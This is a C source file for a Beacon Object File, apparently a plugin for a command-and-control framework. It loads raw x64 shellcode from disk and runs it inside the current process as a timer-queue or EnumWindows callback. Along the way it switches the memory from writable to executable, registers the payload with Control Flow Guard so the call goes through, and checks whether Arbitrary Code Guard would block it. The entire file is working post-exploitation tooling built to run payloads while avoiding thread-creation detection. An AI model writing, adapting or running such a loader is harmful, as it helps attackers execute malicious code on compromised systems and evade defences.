/*
 * bof-callback-inject <shellcode-file> [timer|enumwindows]
 *
 * Execute raw x64 shellcode in the current process as a legitimate callback
 * rather than on a newly created thread:
 *
 *   timer        (default) queue the payload on a timer queue; the payload
 *                runs on a system thread-pool worker as a WAITORTIMERCALLBACK.
 *   enumwindows  invoke the payload as a USER32 EnumWindows callback.
 *
 * Before execution the buffer is allocated RW, written, and switched to RX
 * (never left RWX).  If process Control Flow Guard is enabled, the payload
 * address is registered with SetProcessValidCallTargets() (resolved at
 * runtime from kernelbase.dll) so the callback's indirect call is accepted.
 * If Arbitrary Code Guard (ProcessDynamicCodePolicy) prohibits dynamic code
 * the BOF aborts before attempting VirtualProtect.
 *
 * The payload allocation is deliberately kept resident after the BOF
 * returns: a timer callback may still be queued, and shellcode that starts
 * its own activity cannot be freed safely.  Use a disposable process.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#ifndef CFG_CALL_TARGET_VALID
#define CFG_CALL_TARGET_VALID 0x00000001UL
#endif

typedef BOOL (WINAPI *PFN_SetProcessValidCallTargets)(HANDLE, PVOID, SIZE_T,
                                                       ULONG,
                                                       PCFG_CALL_TARGET_INFO);

typedef struct _CALLBACK_CTX {
    unsigned char *code;
    volatile LONG done;
    volatile LONG invoked;
    HANDLE ev;
} CALLBACK_CTX;

static CALLBACK_CTX *g_ctx = NULL;

static int dynamic_code_blocked(void)
{
    PROCESS_MITIGATION_DYNAMIC_CODE_POLICY p;
    DWORD flags = 0;

    bof_memzero(&p, sizeof(p));
    if (!KERNEL32$GetProcessMitigationPolicy(KERNEL32$GetCurrentProcess(),
            ProcessDynamicCodePolicy, &p, sizeof(p))) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] ACG policy query unavailable (older OS); continuing\n");
        return 0;
    }
    bof_memcpy(&flags, &p, sizeof(flags));
    if (p.ProhibitDynamicCode) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[-] Arbitrary Code Guard (ProhibitDynamicCode) is "
                     "enabled; dynamic executable pages are blocked\n");
        return 1;
    }
    if (p.AllowThreadOptOut)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] ACG uses per-thread opt-out; this thread is not "
                     "opted out, dynamic code may still be blocked\n");
    return 0;
}

/* Mark a private allocation as a valid indirect call target under CFG. */
static int mark_cfg_valid(void *addr, SIZE_T size)
{
    PROCESS_MITIGATION_CONTROL_FLOW_GUARD_POLICY p;
    HMODULE kbase;
    PFN_SetProcessValidCallTargets fn;
    MEMORY_BASIC_INFORMATION mbi;
    ULONG_PTR a = (ULONG_PTR)addr;
    ULONG_PTR base, off;
    SIZE_T region = size;
    CFG_CALL_TARGET_INFO info;
    DWORD err;

    bof_memzero(&p, sizeof(p));
    if (!KERNEL32$GetProcessMitigationPolicy(KERNEL32$GetCurrentProcess(),
            ProcessControlFlowGuardPolicy, &p, sizeof(p))) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] CFG policy query unavailable (older OS); assuming "
                     "CFG is disabled\n");
        return 0;
    }
    if (!p.EnableControlFlowGuard) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] process CFG is disabled; no call-target "
                     "registration needed\n");
        return 0;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] CFG enabled%s; registering shellcode as valid call "
                 "target\n", p.StrictMode ? " (strict mode)" : "");

    kbase = KERNEL32$GetModuleHandleA("kernelbase.dll");
    if (!kbase) kbase = KERNEL32$GetModuleHandleA("kernel32.dll");
    fn = kbase ? (PFN_SetProcessValidCallTargets)(void *)
                 KERNEL32$GetProcAddress(kbase,
                                         "SetProcessValidCallTargets")
               : NULL;
    if (!fn) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[-] SetProcessValidCallTargets not available; indirect "
                     "callback call may be blocked by CFG\n");
        return -1;
    }

    bof_memzero(&mbi, sizeof(mbi));
    if (!KERNEL32$VirtualQuery(addr, &mbi, sizeof(mbi))) {
        bof_error_win32("VirtualQuery(shellcode)", KERNEL32$GetLastError(),
                        "cannot locate the shellcode allocation");
        return -1;
    }
    base = (ULONG_PTR)mbi.AllocationBase;
    if (!base) base = (ULONG_PTR)mbi.BaseAddress;
    if (a < base) {
        BeaconPrintf(CALLBACK_ERROR,
                     "[-] shellcode address is below its allocation base\n");
        return -1;
    }
    off = a - base;
    if (off & 0x0f) {
        BeaconPrintf(CALLBACK_ERROR,
                     "[-] shellcode target is not 16-byte aligned "
                     "(offset 0x%llx); CFG registration skipped\n",
                     (unsigned long long)off);
        return -1;
    }
    if (mbi.RegionSize > 0) region = mbi.RegionSize;

    info.Offset = (ULONG_PTR)off;
    info.Flags = CFG_CALL_TARGET_VALID;
    if (!fn(KERNEL32$GetCurrentProcess(), (PVOID)base, region, 1, &info)) {
        err = KERNEL32$GetLastError();
        bof_error_win32("SetProcessValidCallTargets", err,
                        "CFG rejected the private allocation as a call "
                        "target (image-backed memory may be required)");
        return -1;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] CFG call target registered: base %p offset 0x%llx "
                 "region 0x%llx\n", (void *)base, (unsigned long long)off,
                 (unsigned long long)region);
    return 1;
}

static VOID WINAPI timer_cb(PVOID param, BOOLEAN fired)
{
    CALLBACK_CTX *c = (CALLBACK_CTX *)param;
    (void)fired;
    if (!c) return;
    c->invoked = c->invoked + 1;
    ((void (WINAPI *)(PVOID, BOOLEAN))c->code)(NULL, FALSE);
    c->done = 1;
    if (c->ev) (void)KERNEL32$SetEvent(c->ev);
}

static BOOL CALLBACK enum_cb(HWND hwnd, LPARAM lparam)
{
    CALLBACK_CTX *c = g_ctx;
    if (!c) return FALSE;
    c->invoked = c->invoked + 1;
    ((BOOL (WINAPI *)(HWND, LPARAM))c->code)(hwnd, lparam);
    c->done = 1;
    if (c->ev) (void)KERNEL32$SetEvent(c->ev);
    return FALSE; /* execute the payload once and stop enumeration */
}

void go(char *args, int alen)
{
    datap parser;
    char *path, *mode = (char *)"timer";
    int plen = 0, mlen = 0;
    unsigned char *data = NULL;
    unsigned int size = 0;
    DWORD old = 0;
    int is_timer = 1;
    int cfg_rc;

    BeaconDataParse(&parser, args, alen);
    path = BeaconDataExtract(&parser, &plen);
    mode = BeaconDataExtract(&parser, &mlen);
    if (!path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: callback-inject <shellcode-file> "
                     "[timer|enumwindows]\n");
        return;
    }
    if (!mode || !mode[0]) mode = (char *)"timer";
    if (bof_stricmp(mode, "timer") == 0) is_timer = 1;
    else if (bof_stricmp(mode, "enumwindows") == 0) is_timer = 0;
    else {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: callback-inject <shellcode-file> "
                     "[timer|enumwindows]\n");
        return;
    }

    if (bof_read_file(path, &data, &size) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        bof_error_context("path", path);
        return;
    }
    if (size < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n",
                     size);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ Callback shellcode execution ================\n");
    if (dynamic_code_blocked()) {
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    /* Page-aligned private allocation so CFG offset registration is clean. */
    {
        unsigned char *code = (unsigned char *)KERNEL32$VirtualAlloc(NULL,
                (SIZE_T)size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!code) {
            bof_error_win32("VirtualAlloc(shellcode)", KERNEL32$GetLastError(),
                            "cannot allocate RW payload memory");
            KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
            return;
        }
        bof_memcpy(code, data, size);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        data = code;
    }

    if (!KERNEL32$VirtualProtect(data, (SIZE_T)size, PAGE_EXECUTE_READ,
                                 &old)) {
        bof_error_win32("VirtualProtect(shellcode)", KERNEL32$GetLastError(),
                        "cannot make the payload RX (ACG or AV may block it)");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }
    (void)KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(),
                                         data, (SIZE_T)size);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] payload: %u byte(s) at %p (RW -> RX)\n", size, data);

    cfg_rc = mark_cfg_valid(data, (SIZE_T)size);
    if (cfg_rc < 0)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] continuing without confirmed CFG registration; the "
                     "indirect callback call may fail\n");

    {
        CALLBACK_CTX *ctx = (CALLBACK_CTX *)KERNEL32$VirtualAlloc(NULL,
                sizeof(CALLBACK_CTX), MEM_COMMIT | MEM_RESERVE,
                PAGE_READWRITE);
        if (!ctx) {
            bof_error_win32("VirtualAlloc(context)", KERNEL32$GetLastError(),
                            "cannot allocate callback context");
            KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
            return;
        }
        bof_memzero(ctx, sizeof(*ctx));
        ctx->code = data;
        ctx->ev = KERNEL32$CreateEventA(NULL, TRUE, FALSE, NULL);

        if (is_timer) {
            HANDLE q = KERNEL32$CreateTimerQueue();
            HANDLE timer = NULL;
            int queued = 0;

            if (!q) {
                bof_error_win32("CreateTimerQueue", KERNEL32$GetLastError(),
                                "cannot create the timer queue");
            } else if (!KERNEL32$CreateTimerQueueTimer(&timer, q, timer_cb,
                                                       ctx, 50, 0,
                                                       WT_EXECUTEONLYONCE)) {
                bof_error_win32("CreateTimerQueueTimer",
                                KERNEL32$GetLastError(),
                                "cannot queue the payload as a timer callback");
            } else {
                queued = 1;
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[+] payload queued as timer-queue callback "
                             "(50 ms, WT_EXECUTEONLYONCE)\n");
            }

            if (queued) {
                DWORD w = ctx->ev
                    ? KERNEL32$WaitForSingleObject(ctx->ev, 5000)
                    : WAIT_TIMEOUT;
                if (w == WAIT_OBJECT_0) {
                    BeaconPrintf(CALLBACK_OUTPUT,
                                 "[+] payload callback returned (invocations: "
                                 "%ld)\n", (long)ctx->invoked);
                    if (q) KERNEL32$DeleteTimerQueueEx(q,
                                                       INVALID_HANDLE_VALUE);
                    if (ctx->ev) KERNEL32$CloseHandle(ctx->ev);
                    KERNEL32$VirtualFree(ctx, 0, MEM_RELEASE);
                } else {
                    BeaconPrintf(CALLBACK_OUTPUT,
                                 "[!] callback had not returned after 5 s; "
                                 "payload/context left resident\n");
                    /* ctx/q intentionally kept alive: callback may still run. */
                }
            } else {
                if (q) KERNEL32$DeleteTimerQueueEx(q, INVALID_HANDLE_VALUE);
                if (ctx->ev) KERNEL32$CloseHandle(ctx->ev);
                KERNEL32$VirtualFree(ctx, 0, MEM_RELEASE);
                KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
                return;
            }
        } else {
            g_ctx = ctx;
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] invoking payload as EnumWindows callback\n");
            if (!USER32$EnumWindows(enum_cb, 0)) {
                DWORD err = KERNEL32$GetLastError();
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[*] EnumWindows returned FALSE "
                             "(last error %lu)\n", (unsigned long)err);
            }
            g_ctx = NULL;
            if (ctx->invoked == 0) {
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[-] EnumWindows delivered no callback "
                             "(no window in this desktop?)\n");
                if (ctx->ev) KERNEL32$CloseHandle(ctx->ev);
                KERNEL32$VirtualFree(ctx, 0, MEM_RELEASE);
                KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
                return;
            }
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] payload callback invoked %ld time(s) and "
                         "returned\n", (long)ctx->invoked);
            if (ctx->ev) KERNEL32$CloseHandle(ctx->ev);
            KERNEL32$VirtualFree(ctx, 0, MEM_RELEASE);
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] shellcode allocation at %p remains resident "
                 "(intentional)\n", data);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] callback execution still requires CFG-compatible "
                 "targets and blocks under ACG\n");
}
